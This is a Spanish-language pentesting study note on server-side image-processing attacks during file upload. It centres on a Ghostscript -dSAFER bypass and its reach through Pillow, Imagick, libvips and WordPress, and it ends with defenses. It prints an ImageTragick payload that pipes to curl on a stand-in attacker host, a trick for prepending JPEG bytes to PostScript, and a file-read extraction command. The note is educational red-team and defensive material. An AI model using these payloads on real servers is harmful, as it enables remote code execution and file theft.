---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - File-Upload
Descripción: "Cuando el servidor procesa lo subido, el objetivo deja de ser el web server y pasa a ser la librería de imagen o el intérprete al que esta delega"
Fecha de actualización: 2026-12-15
Nota previa: "[[06 - Uploads limitados - SVG, polyglots y metadatos]]"
Nota siguiente: "[[08 - Archivos comprimidos y documentos - ZIP Slip, symlinks y XXE en OOXML]]"
Area: "[[File Upload.base|File Upload]]"
---

Las notas anteriores atacan el fichero: su extensión, su cabecera, su contenido. Esta ataca **lo que el servidor hace con él**. Si la subida se redimensiona, se convierte, se le genera una miniatura o se le extraen metadatos, <mark style="background: #ADCCFFA6;">el objetivo deja de ser el web server y pasa a ser la librería que procesa el fichero —y, sobre todo, el intérprete al que esa librería delega por detrás—</mark>. En el stack moderno, donde el `.php` directo rara vez ejecuta, este es el vector que más RCE produce.

# La idea central: la extensión no decide quién parsea

El error de modelo mental que hay que romper primero: pensar que un `.png` lo abre un decodificador PNG. <mark style="background: #FF5582A6;">Las librerías de imagen deciden el decodificador por el **contenido**, no por el nombre, y varias de ellas delegan formatos enteros a un proceso externo</mark>. ImageMagick llama a Ghostscript para PostScript, EPS y PDF; libvips llama a ImageMagick (`magickload`) para los formatos que no sabe leer; Pillow arranca Ghostscript desde su decodificador EPS; Qt lo hace desde el plugin EPS de KImageFormats.

```mermaid
flowchart LR
    U["avatar.png<br/>(bytes = PostScript)"] --> A["Pillow / Imagick / libvips / Qt"]
    A -->|"sniff por contenido"| B{"¿Formato<br/>delegado?"}
    B -->|"PNG / JPEG real"| C["Decodificador nativo"]
    B -->|"PS / EPS / PDF"| D["Ghostscript<br/>(proceso aparte)"]
    D --> E["Superficie de un intérprete<br/>PostScript completo"]
```

<mark style="background: #8000E1A6;">La consecuencia operativa: un validador que acepta `.png` porque el nombre y los *magic bytes* dicen PNG puede estar entregando PostScript a un intérprete Turing-completo</mark>. Esa es la grieta que explota la familia de bugs de esta nota.

# Upload2Shell — `CVE-2026-125396`

Es el caso de 2026 y el que conviene entender a fondo, porque reúne todo lo anterior. <mark style="background: #ADCCFFA6;">Es un *bypass* de `-dSAFER` en Ghostscript que convierte «el servidor hace una miniatura de tu fichero» en ejecución de comandos</mark>.

El registro oficial lo titula *"Ghostscript before 10.08.0 -dSAFER Bypass via .putgstringcopy .forceput Recovery"*, lo clasifica como `CWE-648` (*Incorrect Use of Privileged APIs*) y afecta a **todo `ghostpdl` anterior a 10.08.0**.

| Métrica | Valor |
| - | - |
| CVSS 4.0 | **8.5** · `AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| CVSS 3.1 | **7.8** · `AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| CWE | 648 — uso incorrecto de APIs privilegiadas |
| Afectado | `ArtifexSoftware/ghostpdl` < **10.08.0** |
| Publicado | 2026-11-09 (CNA: VulnCheck) · divulgación 2026-09-02 |

> [!warning]+ El vector `AV:L` engaña
> Los dos vectores dicen `AV:L` (*local*) porque Ghostscript se modela como una herramienta de línea de comandos que abre un fichero del disco. <mark style="background: #FFB86CA6;">En el contexto de una web, ese «fichero local» es **tu** subida</mark>, así que el ataque es remoto en la práctica. Por eso el CVE derivado de WordPress —el mismo fallo alcanzado por HTTP— se puntúa `AV:N` y sube a **8.8**. Al reportar, puntúa el CVE de la aplicación, no el de la librería.

## La cadena, paso a paso

Merece la pena seguirla porque es un ejemplo limpio de cómo un *sandbox* implementado dentro del propio intérprete se desmonta desde dentro:

1. El cargador de fuentes Type 1 usa el procedimiento `.putgstringcopy`, en `Resource/Init/gs_fonts.ps`. Ese procedimiento llama al operador privilegiado `.forceput` —que un documento normal no puede invocar— **sin comprobar el tipo de sus operandos**.
2. El documento sustituye el operando de nombre de fichero por un array, de modo que el `copy` previo falla con un error `typecheck`.
3. El propio documento instala un manejador de error que, al dispararse, reordena la pila. La ejecución se reanuda en `.forceput` con el diccionario, la clave y el valor que elige el atacante.
4. `.forceput` escribe un objeto *local* dentro de `systemdict`, que es *global* y sobrevive a un `restore`. Al restaurar, queda una **referencia colgante** (`use-after-free`).
5. Esa referencia da una primitiva de escritura arbitraria en memoria nativa. Con ella se pisa el flag `path_control_active` de la estructura `gs_lib_ctx_core_t` (de `1,0,0,0` a `0,0,0,0`), se amplía `PermitFileWriting` y se limpia `LockFilePermissions`.
6. <mark style="background: #FF5582A6;">`-dSAFER` sigue en la línea de comandos, pero sus comprobaciones están apagadas</mark>. El documento abre entonces un `%pipe%` y ejecuta el comando.

> [!important]+ La lección de diseño: `-dSAFER` no es un sandbox
> `-dSAFER` es una comprobación **dentro del intérprete**, no un filtro del kernel como `seccomp` o un confinamiento como AppArmor. Cualquier primitiva de escritura en memoria lo desactiva. <mark style="background: #8000E1A6;">Esto generaliza: todo «modo seguro» que vive en el mismo espacio de direcciones que el código no confiable es una convención, no un límite</mark>. Lo mismo vale para los *sandbox* de plantillas de [[04 - Evasión de filtros y sandbox en SSTI|SSTI]] y para `disable_functions` de PHP.

## Dónde llega realmente el PostScript

Lo que convierte esto en un problema de *file upload* es la matriz de enrutado. El equipo que lo publicó probó cada camino; estas son las versiones concretas que validaron:

| Librería / ruta | Qué lo dispara | ¿Llega a Ghostscript? |
| - | - | - |
| **Pillow 13.0.0** (Python) | `Image.open()` + `load()`, `crop()` o `thumbnail()` | ✅ El decodificador EPS lo arranca al pedir píxeles |
| **PHP Imagick** (ImageMagick 6.9.12-98) | `Imagick::readImage()` | ✅ Vía el *delegate* PostScript, si `policy.xml` lo permite |
| **libvips 8.15.1** (pyvips, ruby-vips) | `new_from_file()` con acceso a píxeles, `thumbnail()` | ✅ Vía `magickload` → ImageMagick (depende del build) |
| **Qt KImageFormats 5.115.0** | `QImageReader::read()` | ✅ El plugin EPS llama a Ghostscript directamente |
| **Matplotlib 3.11.2** | `imread()` | ⚠️ Solo si el **nombre** acaba en `.eps` |
| **CUPS** (`gstopdf`) | Trabajo de impresión IPP | ✅ Ghostscript corre como `lp` |
| PHP GD · OpenCV · Sharp (binario oficial) · Jimp · Java ImageIO · decodificadores de Go | — | ❌ No enrutan PostScript |

<mark style="background: #FFB8EBA6;">Pillow con solo `Image.open()`, sin tocar píxeles, tampoco dispara nada</mark>: la decodificación es perezosa. Por eso un endpoint que únicamente valida dimensiones puede ser seguro y el que genera la miniatura no.

El fallo escaló a aplicaciones concretas. El más citable es **WordPress Core**, `CVE-2026-65640`: <mark style="background: #FFB86CA6;">RCE con un usuario de rol *Author* o superior</mark> (capacidad `upload_files`), siempre que el servidor tenga Imagick **y** Ghostscript. CVSS 3.0 **8.8**, `CWE-434`, y el parche se retroportó hasta la rama **4.7.35** — señal de lo profundo que estaba el problema. Roundcube cayó por el mismo camino con un adjunto declarado `image/jpeg`, y hubo rutas no autenticadas en plugins de subida pública (Forminator, Essential Addons) y en MediaWiki/PdfHandler, DokuWiki, Mayan EDMS y ResourceSpace.

> [!warning]+ Qué se publicó y qué no
> No hay PoC pública de ejecución de comandos. Lo liberado es `poc-native-write.pdf`, una demostración de **escritura en memoria nativa**: cambia el comportamiento del operador `mul` (29 × 11 devuelve 18 en vez de 319) y lo restaura. Sirve perfectamente como prueba de concepto no destructiva en un informe —demuestra control de memoria sin tocar ficheros ni lanzar procesos—. En un build 10.08.0 parcheado, la búsqueda de la referencia colgante falla antes de la escritura, así que <mark style="background: #FF5582A6;">ese mismo PDF funciona como test de versión</mark>.

> [!info]+ Fuentes de este bloque
> - Registro primario: [CVE Services — CVE-2026-125396](https://cveawg.mitre.org/api/cve/CVE-2026-125396) (título, CVSS 4.0/3.1, CWE-648, rango afectado) · [Artifex bug 709684](https://bugs.ghostscript.com/show_bug.cgi?id=709684) · [commit del parche](https://github.com/ArtifexSoftware/ghostpdl/commit/1484854e0c8ddfda1baa4ad4cd965b8a9790aa81)
> - WordPress: [GHSA-8vr3-7mxf-gx8w](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-8vr3-7mxf-gx8w) y [CVE-2026-65640](https://cveawg.mitre.org/api/cve/CVE-2026-65640) (ramas afectadas y parcheadas)
> - Cadena técnica y matriz de librerías: [pwn.ai — Upload2Shell](https://pwn.ai/upload2shell) (Paulos Yibelo), con la lectura de [Equixly](https://equixly.com/blog/2026/11/23/upload2shell-ghostscript-sandbox-escape-file-upload-rce/)
> - Estado actual del upstream: [Ghostscript News](https://ghostscript.readthedocs.io/en/latest/News.html) — **10.08.1** (2026-12-09) es una *security maintenance release* posterior a 10.08.0

# El catálogo previo sigue vivo

Upload2Shell no sustituye a los clásicos: convive con ellos y conviene probarlos todos, porque dependen de versiones distintas.

- **ImageMagick — ImageTragick (`CVE-2016-3714`)**. Aún aparece en instancias sin `policy.xml` endurecido. Un `.mvg`/`.svg` con un *delegate* malicioso ejecuta comandos:

```text
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/x.jpg"|curl attacker.oast.fun)'
pop graphic-context
```

- **ImageMagick — `CVE-2022-44268`**. Un PNG con un *chunk* `tEXt` cuyo keyword es `profile` y cuyo valor es una ruta hace que ImageMagick **embeba el contenido de ese fichero** en la imagen de salida. Es lectura arbitraria con un oráculo cómodo: subes el PNG, descargas la miniatura y extraes el botín con `identify -verbose salida.png | grep -A50 'Raw profile'`, que lo devuelve en hexadecimal.

- **Ghostscript — `CVE-2023-36664`** (*pipe injection* vía `%pipe%`) y **`CVE-2024-29510`** (*format string*, ≤ 10.03.0, corregida en 10.03.1). Son los predecesores directos de Upload2Shell y comparten el truco de entrega: anteponer *magic bytes* de imagen al PostScript para pasar el validador.

```shell-session
$ printf '\xff\xd8\xff' | cat - exploit.ps > exploit.jpg   # JPEG + PostScript
```

- **Pillow — `CVE-2023-50447`** (≤ 10.1.0). RCE vía `ImageMath.eval()`. El detalle que casi todas las referencias cuentan mal: el fallo no está en los *nombres* de imagen, sino en que `eval()` no valida las **claves** del diccionario `environment`. Inyectar claves con *dunders* de Python (`__class__`, `__builtins__`) escapa al intérprete. Corregido en 10.2.0.

- **ffmpeg**. Un `.avi` o un `.m3u8` malicioso provoca XXE/SSRF si el servidor transcodifica vídeo — el vector real del [reporte de TikTok en HackerOne](https://hackerone.com/reports/1062888).

# Fingerprintear el procesador antes de elegir exploit

Estos exploits son específicos de librería **y** de versión, así que lanzar payloads a ciegas es ruido puro. Lo que sí funciona es deducir la cadena de procesado desde fuera:

1. **¿Hay procesamiento?** Sube una imagen y **descarga el resultado**. Si los bytes no son idénticos (`sha256sum`), algo la reescribió.
2. **¿Quién la reescribió?** El fichero de salida suele delatarlo: `exiftool salida.jpg` revela `Software`/`Encoder` (`ImageMagick 6.9.x`, `Lavc` de ffmpeg); un PNG reencodado por GD pierde todos los *chunks* ancilares; Pillow deja un orden de *chunks* característico. `identify -verbose` sobre la salida, si la tienes en local, es la vía más rápida.
3. **¿Delega a Ghostscript?** Sube un EPS mínimo y legítimo con nombre `.png`. Si el servidor devuelve una imagen rasterizada, hay un intérprete PostScript detrás; si devuelve error de formato, el decodificador es nativo.
4. **¿Qué versión?** Las cabeceras y metadatos de salida suelen dar la versión mayor. Para lo demás, un **oráculo diferencial**: un fichero que solo rompe en versiones vulnerables frente a uno que rompe en todas.

> [!tip]+ El EICAR del procesamiento
> Antes de quemar un exploit, usa un fichero *canario* inofensivo que solo pruebe el enrutado: un EPS que dibuje un cuadrado. Si se renderiza, has confirmado la ruta a Ghostscript sin enviar nada malicioso y sin disparar firmas. El mismo principio que subir un [[12 - Detección y metodología en entornos reales|EICAR para detectar el AV]].

# Defensa real

La corrección de fondo es **no dejar que el contenido elija el decodificador**:

- **Allowlist de formatos en la propia llamada**, no en el validador de subida. En Pillow: `Image.open(f, formats=["PNG","JPEG","GIF","WEBP"])`. Es la única forma de impedir que el decodificador EPS se active.
- **Cortar el *delegate*** en ImageMagick, en `policy.xml`:

```xml
<policy domain="coder" rights="none" pattern="{PS,PS2,PS3,EPS,EPSF,EPSI,PDF,XPS}" />
```

Rompe las miniaturas legítimas de PDF, así que es una medida de contención, no un fix indefinido.

- **Parchear la cadena entera, no solo el host**: Ghostscript viaja dentro de imágenes de contenedor y de *bundles* de aplicación. El paquete del host puede estar al día y el del contenedor no.
- <mark style="background: #FFB86CA6;">**Aislar el worker de renderizado**</mark>: proceso aparte, sin red de salida, con AppArmor/SELinux/seccomp y sin permisos de escritura más allá de su temporal. Es lo que convierte un *sandbox escape* del intérprete en un callejón sin salida.

El resto de contramedidas, en [[14 - Prevención de File Upload Attacks|prevención]].

Procesar una imagen no es lo único que el servidor hace con lo que subes. Cuando lo que acepta es un contenedor —ZIP, TAR, DOCX—, el ataque va contra el extractor: [[08 - Archivos comprimidos y documentos - ZIP Slip, symlinks y XXE en OOXML]].
